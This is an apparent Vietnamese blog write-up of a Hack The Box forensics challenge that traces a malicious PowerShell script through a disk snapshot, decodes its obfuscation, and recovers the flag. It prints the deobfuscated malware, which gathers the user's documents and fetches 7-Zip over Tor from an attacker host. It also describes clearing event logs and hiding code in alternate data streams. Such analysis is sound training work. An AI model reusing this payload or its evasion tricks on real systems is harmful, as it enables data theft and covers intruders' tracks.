---
title: "Artifact Of Dangerous Sighting"
description: "Pandora has been using her computer to uncover the secrets of the elusive relic. She has been relentlessly scouring through all the reports of its sightings...."
pubDate: 2026-04-01
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file tên `2023-03-09T132449_PANDORA.vhdk`
* **Description:** Pandora đang dùng máy tính để tìm hiểu bí mật về cổ vật bí ẩn. Cô ấy không ngừng rà soát toàn bộ các báo cáo về những lần nó xuất hiện. Tuy nhiên, khi quay lại sau giờ nghỉ uống cà phê, tim cô đập thình thịch khi thấy tab Windows Event Viewer đang mở ở mục Security log. Quá kỳ lạ! Lập tức kiểm soát tình hình, cô rút dây mạng, chụp lại snapshot của máy rồi tắt nguồn. Cô quyết tâm tìm ra kẻ nào đang cố phá hoại nghiên cứu của mình, và cách duy nhất là đào sâu theo mọi dấu vết còn sót lại...
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### POOR PANDORA
Đề cho ta một snapshot máy của Pandora, giờ dùng `FTK Imager` để điều tra nó.

Mở snapshot trong FTK, đầu tiên mình tìm file `ConsoleHost_history.txt`. File này thường nằm ở `C:\Users\<USER_NAME>\AppData\Roaming\Windows\PowerShell\PSReadLine` và hay lưu lại toàn bộ lệnh PowerShell mà máy đã gõ, nên nếu attacker có chạy lệnh nào khả nghi thì ta sẽ dễ dàng phát hiện ra.

![](/images/posts/artifact-of-dangerous-sighting/2026-03-31_09-04.png)

Ta có thể thấy rõ dòng đầu tiên trông rất khả nghi. Attacker đã ghi `finalpayload` vào `Alternate data stream` tên `hidden.ps1` của file `C:\Windows\Tasks\ActiveSyncProvider.dll`, sau đó gọi `wevtutil.exe` để xóa một số `Event Log`.

#### DYNAMIC ANALYSIS
Giờ ta đi tìm file `hidden.ps1` đó. Lần theo đường dẫn vừa thấy, mình đã tìm ra nó:

![](/images/posts/artifact-of-dangerous-sighting/2026-03-31_09-06.png)

Ta thấy một script `.ps1` được chạy với các flag `-WindowStyle Hidden` và `-ExecutionPolicy Bypass`, đi kèm với một vài chuỗi Base64.

Decode chuỗi b64 ra thì được một file bị obfuscate rất nặng:

![](/images/posts/artifact-of-dangerous-sighting/2026-03-31_11-50.png)

Đoạn này quá rối để mình tự deobfuscate bằng tay, nên mình chuyển sang phân tích động (dynamic analysis).

Ở cuối đoạn code, mình để ý thấy thứ gọi là `Execution Sink`. Về cơ bản, nếu bạn chỉ viết code mà không thực thi nó thì tất nhiên sẽ chẳng có gì xảy ra, `Execution Sink` là chỗ attacker biến các dòng code thành lệnh thực thi. Ví dụ với một file malware PowerShell `.ps1`, `Sink` chính là chỗ attacker gọi `iex` để chạy payload.

Tương tự trong bài này, khi thấy đoạn code bị obfuscate và có đoạn trông giống `Execution Sink` với pipeline các kiểu, mình thay phần đó bằng lệnh lưu output ra file khác rồi thử `Dynamic Analysis` trên máy ảo để lấy payload ra một cách an toàn. (**Lưu ý**: Cách này cực kỳ nguy hiểm ngoài đời thực nên mình không khuyến khích, nhưng để giải CTF nhanh thì ok).

![](/images/posts/artifact-of-dangerous-sighting/2026-03-31_12-41.png)

Sau khi sửa file, mình ném nó vào máy ảo để chạy:

![](/images/posts/artifact-of-dangerous-sighting/2026-03-31_12-39.png)

Có thể thấy nó trông như một payload khác được bọc bằng `[Char]` để chuyển mảng số nguyên ngược lại thành ký tự ASCII. Mình copy chuỗi đó và viết 1 script Python nhỏ để decode ra đoạn code thực thi:

```python
with open('payload.txt', 'r') as file:
    input_str = file.read()
output_str = ''
for char in input_str.split(' + '):
    char = char.strip('[Char]')
    output_str += chr(int(char))

print(output_str)
```

```bash
PS D:\sv_it\htb\Easy\Easy> python -u "d:\sv_it\htb\Easy\Easy\Artifact Of Dangerous Sighting\Tasks\solve.py"
### .     .       .  .   . .   .   . .    +  .
###   .     .  :     .    .. :. .___---------___.
###        .  .   .    .  :.:. _".^ .^ ^.  '.. :"-_. .
###     .  :       .  .  .:../:            . .^  :.:\.
###         .   . :: +. :.:/: .   .    .        . . .:\
###  .  :    .     . _ :::/:                         .:\
###   .. . .   . - : :.:./.                           .:\
###  .   .     : . : .:.|. ######               #######::|
###   :.. .  :-  : .:  ::|.#######             ########:|
###  .  .  .  ..  .  .. :\ ########           ######## :/
###   .        .+ :: : -.:\ ########         ########.:/
###     .  .+   . . . . :.:\. #######       #######..:/
###       :: . . . . ::.:..:.\                   ..:/
###    .   .   .  .. :  -::::.\.       | |       .:/
###       .  :  .  .  .-:.":.::.\               .:/
###  .      -.   . . . .: .:::.:.\            .:/
### .   .   .  :      : ....::_:..:\   ___   :/
###    .   .  .   .:. .. .  .: :.:.:\       :/
###      +   .   .   : . ::. :.:. .:.|\  .:/|
### SCRIPT TO DELAY HUMAN RESEARCH ON RELIC RECLAMATION
### STAY QUIET - HACK THE HUMANS - STEAL THEIR SECRETS - FIND THE RELIC
### GO ALLIENS ALLIANCE !!!
function makePass
{
    $alph=@();
    65..90|foreach-object{$alph+=[char]$_};
    $num=@();
    48..57|foreach-object{$num+=[char]$_};

    $res = $num + $alph | Sort-Object {Get-Random};
    $res = $res -join '';
    return $res;
}

function makeFileList
{
    $files = cmd /c where /r $env:USERPROFILE *.pdf *.doc *.docx *.xls *.xlsx *.pptx *.ppt *.txt *.csv *.htm *.html *.php;
    $List = $files -split '\r';
    return $List;
}

function compress($Pass)
{
    $tmp = $env:TEMP;
    $s = 'https://relic-reclamation-anonymous.alien:1337/prog/';
    $link_7zdll = $s + '7z.dll';
    $link_7zexe = $s + '7z.exe';

    $7zdll = '"'+$tmp+'\7z.dll"';
    $7zexe = '"'+$tmp+'\7z.exe"';
    cmd /c curl -s -x socks5h://localhost:9050 $link_7zdll -o $7zdll;
    cmd /c curl -s -x socks5h://localhost:9050 $link_7zexe -o $7zexe;

    $argExtensions = '*.pdf *.doc *.docx *.xls *.xlsx *.pptx *.ppt *.txt *.csv *.htm *.html *.php';

    $argOut = 'Desktop\AllYourRelikResearchHahaha_{0}.zip' -f (Get-Random -Minimum 100000 -Maximum 200000).ToString();    
    $argPass = '-p' + $Pass;

    Start-Process -WindowStyle Hidden -Wait -FilePath $tmp'\7z.exe' -ArgumentList 'a', $argOut, '-r', $argExtensions, $argPass -ErrorAction Stop;
}

$Pass = makePass;
$fileList = @(makeFileList);
$fileResult = makeFileListTable $fileList;
compress $Pass;
$TopSecretCodeToDisableScript = "HTB{Y0U_C4nt_St0p_Th3_Alli4nc3}"
```



#### STATIC ANALYSIS
Sau khi giải xong bài này mình có tìm hiểu thêm để thực sự hiểu `hidden.ps1` làm gì, cụ thể như sau:
```ps1
${[~@} = $(); ${!!@!!]} = ++${[~@}; ${[[!} = --${[~@} + ${!!@!!]} + ${!!@!!]}; ${~~~]} = ${[[!} + ${!!@!!]}; ${[!![!} = ${[[!} + ${[[!}; ${(~(!} = ${~~~]} + ${[[!}; ${!~!))} = ${[!![!} + ${[[!}; ${((!} = ${!!@!!]} + ${[!![!} + ${[[!}; ${=!!@!!}  = ${~~~]} - ${!!@!!]} + ${!~!))}; ${!=} =  ${((!} - ${~~~]} + ${!~!))} - ${!!@!!]}; ${=@!~!} = "".("$(@{})"[14]+"$(@{})"[16]+"$(@{})"[21]+"$(@{})"[27]+"$?"[1]+"$(@{})"[3]); ${=@!~!} = "$(@{})"[14]+"$?"[3]+"${=@!~!}"[27]; ${@!=} = "["+"$(@{})"[7]+"$(@{})"[22]+"$(@{})"[20]+"$?"[1]+"]";
....
# Alot more but these lines contain a big secret so lets deobfuscate it first.
```
Format lại cho dễ nhìn một chút:
```ps1
${[~@} = $(); 
${!!@!!]} = ++${[~@}; 
${[[!} = --${[~@} + ${!!@!!]} + ${!!@!!]}; 
${~~~]} = ${[[!} + ${!!@!!]}; 
${[!![!} = ${[[!} + ${[[!}; 
${(~(!} = ${~~~]} + ${[[!}; 
${!~!))} = ${[!![!} + ${[[!}; 
${((!} = ${!!@!!]} + ${[!![!} + ${[[!}; 
${=!!@!!}  = ${~~~]} - ${!!@!!]} + ${!~!))}; 
${!=} =  ${((!} - ${~~~]} + ${!~!))} - ${!!@!!]}; 


${=@!~!} = "".("$(@{})"[14]+"$(@{})"[16]+"$(@{})"[21]+"$(@{})"[27]+"$?"[1]+"$(@{})"[3]); 
${=@!~!} = "$(@{})"[14]+"$?"[3]+"${=@!~!}"[27]; 
${@!=} = "["+"$(@{})"[7]+"$(@{})"[22]+"$(@{})"[20]+"$?"[1]+"]";
```
Đầu tiên, nó gán `null` cho `{[~@}`, rồi dùng các toán tử để gán giá trị cho 9 biến tiếp theo.

Tuy nhiên, ba dòng kế tiếp mới là chỗ nguy hiểm thực sự: `"$(@{})"[14]`. Để hiểu đoạn này, ta cần tách thành 3 bước:
1. Sau khi tìm hiểu, trong PowerShell, `$(@{})` sẽ tạo ra một `Hashtable` rỗng.
2. Sau đó attacker chuyển nó sang kiểu string bằng `" "`, tương đương với method `.ToString()` trong `.NET`. Mặc định khi tạo một object rỗng, `.NET` sẽ trả về tên đầy đủ (fully qualified name) của kiểu dữ liệu đó. Ở đây `Hashtable` là một object thuộc class `.NET`, nên khi gọi `.ToString()` nó sẽ trả về tên là `System.Collections.Hashtable`. Vậy cả cụm `"$(@{})"` sẽ cho ra chuỗi: `System.Collections.Hashtable`.
3. Tiếp theo attacker lấy ký tự ở vị trí index 14 trong chuỗi đó: `i`.

Còn lại cụm `"$?"[1]`:
1. `$?` trả về trạng thái boolean của lệnh trước đó. Nếu lệnh chạy thành công, nó trả về `True`.
2. Bọc nó trong `" "`, PowerShell thực hiện string interpolation giống như mình đã giải thích ở trên.
3. Lấy vị trí index 1 trong chuỗi đó, chính là `r`.

Bạn có thể đọc thêm về cách PowerShell và .NET chuyển đổi tại đây:

[About Quoting Rules](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_quoting_rules?view=powershell-7.6)

[About Hash Tables](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_hash_tables?view=powershell-7.6)

[Object.ToString Method](https://learn.microsoft.com/en-us/dotnet/api/system.object.tostring?view=net-10.0)

Giờ ta đã có thể deobfuscate dòng đầu tiên:
```ps1
${=@!~!} = "".insert
```
Tuy nhiên, ta để ý ở đây không có dấu `()` để gọi hàm insert. Trong trường hợp này, PowerShell sẽ gán `Method Definition` của hàm `insert` cho `${=@!~!}`. Điều này biến `${=@!~!}` thành một `Object` kiểu `PSMethod`.

[About Methods](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_methods?view=powershell-7.6)

Chuyển sang dòng lệnh thứ hai: `${=@!~!} = "$(@{})"[14]+"$?"[3]+"${=@!~!}"[27];`
Tương tự dòng đầu, ta dễ dàng lấy được 2 ký tự đầu là `ie`. Đến đây mình đã khá rõ attacker đang chạy `iex`, nhưng cứ thử hiểu kỹ lệnh này xem sao. Phần khó nằm ở `"${=@!~!}"[27]`. Như mình đã nói ở trên, biến `${=@!~!}` lúc này là một `Method`. Trong PowerShell, khi chuyển một `Method` sang string, nó sẽ trả về `Signature` của method đó. Signature của `.Insert()` trên một chuỗi được định nghĩa là:
```bash
string Insert(int startIndex, string value)
```
Đếm thử thì index 27 chính là `x`. Vậy là ta có chuỗi `iex` - `Invoke-Expression`.

Dòng thứ ba `${@!=} = "["+"$(@{})"[7]+"$(@{})"[22]+"$(@{})"[20]+"$?"[1]+"]";` về cơ bản chính là:
```powershell
${@!=} = [Char]
```

Có công thức rồi, giờ deobfuscate toàn bộ script. Dùng Notepad bấm `Ctrl+F` để thay thế các chuỗi obfuscated thành dạng đọc được, sau một lúc mình thu được:
```powershell
${[~@} = 0;                                          
${!!@!!]} = ++0;                                     
${[[!} = --0 + 1 + 1;                
${~~~]} = 2 + 1;                             
${[!![!} = 2 + 2;                                
${(~(!} = 3 + 2;                               
${!~!))} = 4 + 2;                             
${((!} = 1 + 4 + 2;                  
${=!!@!!}  = 3 - 1 + 6;             
${!=} =  7 - 3 + 6 - 1;         

${=@!~!} = "".insert
${=@!~!} = iex
${@!=} = [Char]

"[Char]35 + [Char]35 + [Char]35 + [Char]32 + [Char]46 + [Char]32 + [Char]32 + [Char]32 + [Char]32 + [Char]32 + [Char]46 + [Char]32 + [Char]32 + [Char]32 + [Char]32 + [Char]32 + [Char]32 + [Char]32 + [Char]46 + [Char]32 + ... + [Char]10 | iex" |&iex
```

Bạn có thể thấy rõ hai pipeline đóng vai trò là `Sink` như mình đã nhắc ở trên. Sau đó dùng lại đúng script kia để decode là sẽ ra được cùng flag đó.

## 3. Solution
1. **Kết quả:** Flag là `HTB{Y0U_C4nt_St0p_Th3_Alli4nc3}`
